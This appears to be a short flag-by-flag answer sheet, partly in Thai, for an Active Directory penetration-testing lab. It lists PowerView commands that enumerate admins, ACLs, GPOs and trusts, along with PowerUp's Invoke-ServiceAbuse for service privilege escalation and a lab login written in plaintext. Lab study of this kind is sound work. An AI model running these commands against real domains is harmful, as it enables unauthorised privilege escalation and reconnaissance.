### Flag 1

```powershell
Get-DomainGroupMember -Identity "Enterprise Admins" -Domain moneycorp.local 
```

---
### Flag 2

```powershell
Find-InterestingDomainAcl -ResolveGUIDs | ?{$_.IdentityReferenceName -match "RDPUsers"}
```

---
### Flag 3

**ขั้นที่ 1 — หา gplink จาก OU ก่อน**
```powershell
Get-DomainOU -Identity "StudentMachines" | select gplink
```

**ขั้นที่ 2 — เอา GUID จาก gplink ไปหา GPO**
```powershell
Get-DomainGPO -Identity "{GUID ที่ได้มา}"
```

---
### Flag 4

```powershell
Get-DomainTrust -Domain dollarcorp.moneycorp.local
```

---
### Flag 5

```powershell
. .\PowerUp.ps1

Invoke-AllChecks
```

---
### Flag 6

```powershell
. C:\AD\Tools\PowerUp.ps1    #ได้ flag แล้ว                            
```

```powershell
Invoke-ServiceAbuse -Name 'AbyssWebServer'
```

```powershell
runas /user:john cmd.exe 
```

---
### Flag 7

```http
http://172.16.3.11:8080/ <-- เยี่ยมชมหน้าเว็บแล้ว login builduser:builuser -->
```

---
### Flag 8

```

```